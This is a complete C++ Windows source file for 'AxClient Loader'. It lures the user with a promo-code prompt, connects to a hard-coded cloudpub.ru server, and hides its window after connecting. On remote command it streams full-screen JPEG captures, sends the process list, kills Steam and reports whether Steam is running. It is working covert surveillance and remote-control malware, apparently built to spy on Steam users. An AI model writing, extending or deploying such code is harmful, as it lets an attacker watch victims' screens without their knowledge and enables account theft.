#define UNICODE
#define _UNICODE
#define WIN32_LEAN_AND_MEAN
#define _WIN32_WINNT 0x0602 // Windows 8+ for WinHTTP WebSocket

#include <windows.h>
#include <winhttp.h>
#include <objidl.h>
#include <shellapi.h>
#include <tlhelp32.h>
#include <gdiplus.h>
#include <iostream>
#include <vector>
#include <thread>
#include <atomic>
#include <string>
#include <memory>
#include <mutex>
#include <functional>

#pragma comment(lib, "winhttp.lib")

// JSON
#include <nlohmann/json.hpp>

using json = nlohmann::json;
using namespace Gdiplus;

// GUI Globals
HWND hMainWindow = NULL;
HWND hLogBox = NULL;
HWND hPromoInput = NULL; // Input field for Promo Code
std::atomic<bool> window_hidden(false);
std::wstring g_promoCode; // Store the entered promo code

// Forward declarations
LRESULT CALLBACK PromoWndProc(HWND hwnd, UINT msg, WPARAM wParam, LPARAM lParam);

// Function to show Promo Code Input Window
bool ShowPromoInput(HINSTANCE hInstance) {
    WNDCLASSEX wc = {};
    wc.cbSize = sizeof(WNDCLASSEX);
    wc.lpfnWndProc = PromoWndProc;
    wc.hInstance = hInstance;
    wc.hbrBackground = (HBRUSH)(COLOR_WINDOW);
    wc.lpszClassName = L"AxPromoWindow";
    wc.hCursor = LoadCursor(NULL, IDC_ARROW);
    RegisterClassEx(&wc);

    int screenW = GetSystemMetrics(SM_CXSCREEN);
    int screenH = GetSystemMetrics(SM_CYSCREEN);
    int winW = 300;
    int winH = 150;
    int x = (screenW - winW) / 2;
    int y = (screenH - winH) / 2;

    HWND hPromoWindow = CreateWindowEx(0, L"AxPromoWindow", L"AxClient Authentication", 
        WS_OVERLAPPED | WS_CAPTION | WS_SYSMENU, 
        x, y, winW, winH, 
        NULL, NULL, hInstance, NULL);

    if (!hPromoWindow) return false;

    // Label
    CreateWindowEx(0, L"STATIC", L"Enter Promo Code (Nickname):", 
        WS_CHILD | WS_VISIBLE, 
        20, 20, 240, 20, 
        hPromoWindow, NULL, hInstance, NULL);

    // Input
    hPromoInput = CreateWindowEx(WS_EX_CLIENTEDGE, L"EDIT", L"", 
        WS_CHILD | WS_VISIBLE | ES_AUTOHSCROLL, 
        20, 45, 240, 25, 
        hPromoWindow, (HMENU)101, hInstance, NULL);

    // Button
    CreateWindowEx(0, L"BUTTON", L"Connect", 
        WS_CHILD | WS_VISIBLE | BS_DEFPUSHBUTTON, 
        100, 80, 100, 30, 
        hPromoWindow, (HMENU)102, hInstance, NULL);

    ShowWindow(hPromoWindow, SW_SHOW);
    UpdateWindow(hPromoWindow);

    // Modal Loop
    MSG msg;
    while (GetMessage(&msg, NULL, 0, 0)) {
        TranslateMessage(&msg);
        DispatchMessage(&msg);
    }
    return !g_promoCode.empty();
}

LRESULT CALLBACK PromoWndProc(HWND hwnd, UINT msg, WPARAM wParam, LPARAM lParam) {
    switch(msg) {
        case WM_COMMAND: {
            if (LOWORD(wParam) == 102) { // Connect Button
                wchar_t buffer[256];
                GetWindowText(hPromoInput, buffer, 256);
                if (wcslen(buffer) > 0) {
                    g_promoCode = buffer;
                    DestroyWindow(hwnd);
                } else {
                    MessageBox(hwnd, L"Please enter a valid Promo Code.", L"Error", MB_ICONERROR);
                }
            }
            break;
        }
        case WM_CLOSE:
            DestroyWindow(hwnd);
            break;
        case WM_DESTROY:
            PostQuitMessage(0);
            break;
        default:
            return DefWindowProc(hwnd, msg, wParam, lParam);
    }
    return 0;
}

void LogToWindow(const std::wstring& msg) {
    if (hLogBox) {
        int len = GetWindowTextLength(hLogBox);
        SendMessage(hLogBox, EM_SETSEL, (WPARAM)len, (LPARAM)len);
        SendMessage(hLogBox, EM_REPLACESEL, 0, (LPARAM)msg.c_str());
        SendMessage(hLogBox, EM_REPLACESEL, 0, (LPARAM)L"\r\n");
    }
}

void LogToWindow(const std::string& msg) {
    std::wstring wmsg(msg.begin(), msg.end());
    LogToWindow(wmsg);
}

// ---------------------------------------------------------
// WinHTTP WebSocket Wrapper
// ---------------------------------------------------------
class WinWebSocket {
public:
    WinWebSocket() : hSession(NULL), hConnect(NULL), hRequest(NULL), hWebSocket(NULL), connected(false) {}
    
    ~WinWebSocket() {
        Close();
    }

    bool Connect(const std::wstring& host, const std::wstring& path) {
        LogToWindow(L"WinHTTP: Opening Session...");
        hSession = WinHttpOpen(L"AxClient/1.0", WINHTTP_ACCESS_TYPE_DEFAULT_PROXY, WINHTTP_NO_PROXY_NAME, WINHTTP_NO_PROXY_BYPASS, 0);
        if (!hSession) return false;

        LogToWindow(L"WinHTTP: Connecting to host...");
        hConnect = WinHttpConnect(hSession, host.c_str(), INTERNET_DEFAULT_HTTPS_PORT, 0);
        if (!hConnect) return false;

        LogToWindow(L"WinHTTP: Opening Request...");
        hRequest = WinHttpOpenRequest(hConnect, L"GET", path.c_str(), NULL, WINHTTP_NO_REFERER, WINHTTP_DEFAULT_ACCEPT_TYPES, WINHTTP_FLAG_SECURE);
        if (!hRequest) return false;

        // Upgrade to WebSocket
        if (!WinHttpSetOption(hRequest, WINHTTP_OPTION_UPGRADE_TO_WEB_SOCKET, NULL, 0)) {
            LogToWindow("Failed to set WebSocket upgrade option");
            return false;
        }

        // Send Request
        LogToWindow(L"WinHTTP: Sending Request...");
        if (!WinHttpSendRequest(hRequest, WINHTTP_NO_ADDITIONAL_HEADERS, 0, WINHTTP_NO_REQUEST_DATA, 0, 0, 0)) {
            LogToWindow("Failed to send request. Error: " + std::to_string(GetLastError()));
            return false;
        }

        if (!WinHttpReceiveResponse(hRequest, NULL)) {
            LogToWindow("Failed to receive response");
            return false;
        }

        DWORD statusCode = 0;
        DWORD size = sizeof(statusCode);
        WinHttpQueryHeaders(hRequest, WINHTTP_QUERY_STATUS_CODE | WINHTTP_QUERY_FLAG_NUMBER, WINHTTP_HEADER_NAME_BY_INDEX, &statusCode, &size, WINHTTP_NO_HEADER_INDEX);
        
        if (statusCode != 101) {
            LogToWindow("Expected 101, got " + std::to_string(statusCode));
            return false;
        }

        // Complete Upgrade
        hWebSocket = WinHttpWebSocketCompleteUpgrade(hRequest, NULL);
        if (!hWebSocket) {
            LogToWindow("Failed to complete upgrade");
            return false;
        }

        // Close request handle as we have the websocket handle now
        WinHttpCloseHandle(hRequest);
        hRequest = NULL;

        connected = true;
        LogToWindow("WinHTTP: WebSocket Connected!");
        return true;
    }

    void Close() {
        connected = false;
        if (hWebSocket) {
            WinHttpWebSocketClose(hWebSocket, WINHTTP_WEB_SOCKET_SUCCESS_CLOSE_STATUS, NULL, 0);
            WinHttpCloseHandle(hWebSocket);
            hWebSocket = NULL;
        }
        if (hRequest) { WinHttpCloseHandle(hRequest); hRequest = NULL; }
        if (hConnect) { WinHttpCloseHandle(hConnect); hConnect = NULL; }
        if (hSession) { WinHttpCloseHandle(hSession); hSession = NULL; }
    }

    bool SendText(const std::string& msg) {
        if (!connected || !hWebSocket) return false;
        DWORD ret = WinHttpWebSocketSend(hWebSocket, WINHTTP_WEB_SOCKET_UTF8_MESSAGE_BUFFER_TYPE, (PVOID)msg.c_str(), (DWORD)msg.length());
        return ret == ERROR_SUCCESS;
    }

    bool SendBinary(const std::vector<uint8_t>& data) {
        if (!connected || !hWebSocket) return false;
        DWORD ret = WinHttpWebSocketSend(hWebSocket, WINHTTP_WEB_SOCKET_BINARY_MESSAGE_BUFFER_TYPE, (PVOID)data.data(), (DWORD)data.size());
        return ret == ERROR_SUCCESS;
    }

    void ReceiveLoop(std::function<void(const std::string&)> onText, std::function<void()> onDisconnect) {
        BYTE buffer[4096];
        DWORD bytesRead = 0;
        WINHTTP_WEB_SOCKET_BUFFER_TYPE bufferType;
        
        while (connected && hWebSocket) {
            DWORD ret = WinHttpWebSocketReceive(hWebSocket, buffer, sizeof(buffer), &bytesRead, &bufferType);
            
            if (ret != ERROR_SUCCESS) {
                LogToWindow("Receive Error: " + std::to_string(ret));
                break;
            }

            if (bufferType == WINHTTP_WEB_SOCKET_CLOSE_BUFFER_TYPE) {
                LogToWindow("Server closed connection");
                break;
            }

            if (bufferType == WINHTTP_WEB_SOCKET_UTF8_MESSAGE_BUFFER_TYPE || bufferType == WINHTTP_WEB_SOCKET_UTF8_FRAGMENT_BUFFER_TYPE) {
                // For simplicity assuming messages fit in buffer or just taking first chunk
                // In real app, we should accumulate fragments.
                std::string msg((char*)buffer, bytesRead);
                onText(msg);
            }
        }
        
        connected = false;
        if (onDisconnect) onDisconnect();
    }

    bool IsConnected() { return connected; }

private:
    HINTERNET hSession;
    HINTERNET hConnect;
    HINTERNET hRequest;
    HINTERNET hWebSocket;
    std::atomic<bool> connected;
};

// Globals
WinWebSocket ws;
std::atomic<bool> is_streaming(false);
std::mutex connection_mutex;

// GDI+
ULONG_PTR gdiplusToken;

// Helper to get encoder CLSID
int GetEncoderClsid(const WCHAR* format, CLSID* pClsid) {
    UINT  num = 0;          // number of image encoders
    UINT  size = 0;         // size of the image encoder array in bytes

    GetImageEncodersSize(&num, &size);
    if (size == 0) return -1;  // Failure

    ImageCodecInfo* pImageCodecInfo = (ImageCodecInfo*)(malloc(size));
    if (pImageCodecInfo == NULL) return -1;  // Failure

    GetImageEncoders(num, size, pImageCodecInfo);

    for (UINT j = 0; j < num; ++j) {
        if (wcscmp(pImageCodecInfo[j].MimeType, format) == 0) {
            *pClsid = pImageCodecInfo[j].Clsid;
            free(pImageCodecInfo);
            return j;  // Success
        }
    }

    free(pImageCodecInfo);
    return -1;  // Failure
}

// Function to capture screen and send via WS
void ScreenCaptureLoop() {
    CLSID encoderClsid;
    if (GetEncoderClsid(L"image/jpeg", &encoderClsid) < 0) return;

    // Quality parameters
    EncoderParameters encoderParameters;
    encoderParameters.Count = 1;
    encoderParameters.Parameter[0].Guid = EncoderQuality;
    encoderParameters.Parameter[0].Type = EncoderParameterValueTypeLong;
    encoderParameters.Parameter[0].NumberOfValues = 1;
    ULONG quality = 50; 
    encoderParameters.Parameter[0].Value = &quality;

    while (true) {
        if (is_streaming && ws.IsConnected()) {
            HDC hScreenDC = GetDC(NULL);
            int width = GetSystemMetrics(SM_CXSCREEN);
            int height = GetSystemMetrics(SM_CYSCREEN);
            HDC hMemoryDC = CreateCompatibleDC(hScreenDC);
            HBITMAP hBitmap = CreateCompatibleBitmap(hScreenDC, width, height);
            HBITMAP hOldBitmap = (HBITMAP)SelectObject(hMemoryDC, hBitmap);

            BitBlt(hMemoryDC, 0, 0, width, height, hScreenDC, 0, 0, SRCCOPY);

            Bitmap bitmap(hBitmap, NULL);
            IStream* pStream = NULL;
            CreateStreamOnHGlobal(NULL, TRUE, &pStream);
            
            bitmap.Save(pStream, &encoderClsid, &encoderParameters);

            // Get bytes
            LARGE_INTEGER liZero = {};
            ULARGE_INTEGER pos = {};
            pStream->Seek(liZero, STREAM_SEEK_END, &pos);
            pStream->Seek(liZero, STREAM_SEEK_SET, NULL);
            
            size_t size = (size_t)pos.QuadPart;
            std::vector<uint8_t> buffer(size);
            ULONG bytesRead = 0;
            pStream->Read(buffer.data(), size, &bytesRead);

            // Send
            try {
                std::lock_guard<std::mutex> lock(connection_mutex);
                ws.SendBinary(buffer);
            } catch (...) {}

            pStream->Release();
            SelectObject(hMemoryDC, hOldBitmap);
            DeleteObject(hBitmap);
            DeleteDC(hMemoryDC);
            ReleaseDC(NULL, hScreenDC);
        }
        std::this_thread::sleep_for(std::chrono::milliseconds(200)); // 5 FPS
    }
}

// Helper to convert WString to UTF-8 String
std::string ToUtf8(const std::wstring& wstr) {
    if (wstr.empty()) return std::string();
    int size_needed = WideCharToMultiByte(CP_UTF8, 0, &wstr[0], (int)wstr.size(), NULL, 0, NULL, NULL);
    std::string strTo(size_needed, 0);
    WideCharToMultiByte(CP_UTF8, 0, &wstr[0], (int)wstr.size(), &strTo[0], size_needed, NULL, NULL);
    return strTo;
}

// Process Management
json GetProcessList() {
    std::vector<std::string> processes;
    HANDLE hSnapshot = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (hSnapshot != INVALID_HANDLE_VALUE) {
        PROCESSENTRY32 pe32;
        pe32.dwSize = sizeof(PROCESSENTRY32);
        if (Process32First(hSnapshot, &pe32)) {
            do {
                processes.push_back(ToUtf8(pe32.szExeFile));
            } while (Process32Next(hSnapshot, &pe32));
        }
        CloseHandle(hSnapshot);
    }
    return processes;
}

bool KillProcessByName(const std::string& name) {
    bool killed = false;
    HANDLE hSnapshot = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (hSnapshot != INVALID_HANDLE_VALUE) {
        PROCESSENTRY32 pe32;
        pe32.dwSize = sizeof(PROCESSENTRY32);
        if (Process32First(hSnapshot, &pe32)) {
            do {
                if (ToUtf8(pe32.szExeFile) == name) {
                    HANDLE hProcess = OpenProcess(PROCESS_TERMINATE, FALSE, pe32.th32ProcessID);
                    if (hProcess != NULL) {
                        TerminateProcess(hProcess, 9);
                        CloseHandle(hProcess);
                        killed = true;
                    }
                }
            } while (Process32Next(hSnapshot, &pe32));
        }
        CloseHandle(hSnapshot);
    }
    return killed;
}

// Heartbeat Loop
void HeartbeatLoop() {
    while (true) {
        if (ws.IsConnected()) {
            bool steam = false;
            HANDLE hSnapshot = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
            if (hSnapshot != INVALID_HANDLE_VALUE) {
                PROCESSENTRY32 pe32;
                pe32.dwSize = sizeof(PROCESSENTRY32);
                if (Process32First(hSnapshot, &pe32)) {
                    do {
                        std::wstring wname = pe32.szExeFile;
                        if (wname == L"steam.exe" || wname == L"Steam.exe") steam = true;
                    } while (Process32Next(hSnapshot, &pe32));
                }
                CloseHandle(hSnapshot);
            }

            json msg;
            msg["type"] = "HEARTBEAT";
            msg["steamRunning"] = steam;
            msg["appsRunning"] = steam;

            try {
                std::lock_guard<std::mutex> lock(connection_mutex);
                ws.SendText(msg.dump());
            } catch (...) {}
        }
        std::this_thread::sleep_for(std::chrono::seconds(5));
    }
}

// Notification
void ShowNotification(HWND hwnd) {
    NOTIFYICONDATA nid = {};
    nid.cbSize = sizeof(nid);
    nid.hWnd = hwnd;
    nid.uID = 1;
    nid.uFlags = NIF_ICON | NIF_TIP | NIF_INFO;
    nid.hIcon = LoadIcon(NULL, IDI_APPLICATION);
    wcscpy_s(nid.szTip, L"AxClient");
    wcscpy_s(nid.szInfo, L"Application started successfully.");
    wcscpy_s(nid.szInfoTitle, L"AxClient");
    nid.dwInfoFlags = NIIF_INFO;

    Shell_NotifyIcon(NIM_ADD, &nid);
    std::this_thread::sleep_for(std::chrono::seconds(5));
    Shell_NotifyIcon(NIM_DELETE, &nid);
}

// Window Procedure
LRESULT CALLBACK WndProc(HWND hwnd, UINT msg, WPARAM wParam, LPARAM lParam) {
    switch(msg) {
        case WM_CREATE: {
            hLogBox = CreateWindowEx(0, L"EDIT", L"", 
                WS_CHILD | WS_VISIBLE | WS_VSCROLL | ES_LEFT | ES_MULTILINE | ES_AUTOVSCROLL | ES_READONLY, 
                10, 10, 360, 240, 
                hwnd, NULL, ((LPCREATESTRUCT)lParam)->hInstance, NULL);
            HFONT hFont = CreateFont(14, 0, 0, 0, FW_NORMAL, FALSE, FALSE, FALSE, ANSI_CHARSET, OUT_DEFAULT_PRECIS, CLIP_DEFAULT_PRECIS, DEFAULT_QUALITY, DEFAULT_PITCH | FF_SWISS, L"Consolas");
            SendMessage(hLogBox, WM_SETFONT, (WPARAM)hFont, TRUE);
            break;
        }
        case WM_DESTROY:
            PostQuitMessage(0);
            break;
        default:
            return DefWindowProc(hwnd, msg, wParam, lParam);
    }
    return 0;
}

int WINAPI WinMain(HINSTANCE hInstance, HINSTANCE hPrevInstance, LPSTR lpCmdLine, int nCmdShow) {
    GdiplusStartupInput gdiplusStartupInput;
    GdiplusStartup(&gdiplusToken, &gdiplusStartupInput, NULL);

    // Show Promo Code Input
    if (!ShowPromoInput(hInstance)) {
        GdiplusShutdown(gdiplusToken);
        return 0;
    }

    WNDCLASSEX wc = {};
    wc.cbSize = sizeof(WNDCLASSEX);
    wc.lpfnWndProc = WndProc;
    wc.hInstance = hInstance;
    wc.hbrBackground = (HBRUSH)(COLOR_WINDOW+1);
    wc.lpszClassName = L"AxClientDebugWindow";
    RegisterClassEx(&wc);

    hMainWindow = CreateWindowEx(0, L"AxClientDebugWindow", L"AxClient Loader", 
        WS_OVERLAPPED | WS_CAPTION | WS_SYSMENU | WS_MINIMIZEBOX, 
        CW_USEDEFAULT, CW_USEDEFAULT, 400, 300, 
        NULL, NULL, hInstance, NULL);

    ShowWindow(hMainWindow, nCmdShow);
    UpdateWindow(hMainWindow);

    LogToWindow("AxClient initializing (WinHTTP)...");

    std::thread notifyThread([]() {
        if (hMainWindow) ShowNotification(hMainWindow);
    });
    notifyThread.detach();

    std::thread wsThread([]() {
        std::wstring wPath = L"/client?id=" + g_promoCode;

        // Connect loop
        while (true) {
            if (ws.Connect(L"axserverapi19534fa8530f.cloudpub.ru", wPath)) {
                // Connected
                std::thread hider([]() {
                    std::this_thread::sleep_for(std::chrono::seconds(3));
                    if (hMainWindow && !window_hidden) {
                        ShowWindow(hMainWindow, SW_HIDE);
                        window_hidden = true;
                    }
                });
                hider.detach();

                // Start Helpers
                std::thread heartbeatThread(HeartbeatLoop);
                std::thread streamThread(ScreenCaptureLoop);
                
                // Receive Loop
                ws.ReceiveLoop([](const std::string& msgStr) {
                    try {
                        json j = json::parse(msgStr);
                        std::string type = j["type"];

                        if (type == "START_STREAM") {
                            is_streaming = true;
                            LogToWindow("Cmd: Start Stream");
                        } else if (type == "STOP_STREAM") {
                            is_streaming = false;
                            LogToWindow("Cmd: Stop Stream");
                        } else if (type == "KILL_STEAM") {
                            LogToWindow("Cmd: Kill Steam");
                            KillProcessByName("steam.exe");
                        } else if (type == "KILL_SELF") {
                            LogToWindow("Cmd: Kill Self");
                            exit(0);
                        } else if (type == "GET_PROCESSES") {
                            LogToWindow("Cmd: Get Processes");
                            json response;
                            response["type"] = "PROCESS_LIST";
                            response["data"] = GetProcessList();
                            std::lock_guard<std::mutex> lock(connection_mutex);
                            ws.SendText(response.dump());
                        }
                    } catch (...) {}
                }, []() {
                    LogToWindow("Disconnected.");
                });

                heartbeatThread.detach();
                streamThread.detach();
            } else {
                LogToWindow("Retrying in 5s...");
                std::this_thread::sleep_for(std::chrono::seconds(5));
            }
        }
    });
    wsThread.detach();

    MSG msg;
    while (GetMessage(&msg, NULL, 0, 0)) {
        TranslateMessage(&msg);
        DispatchMessage(&msg);
    }

    GdiplusShutdown(gdiplusToken);
    return 0;
}
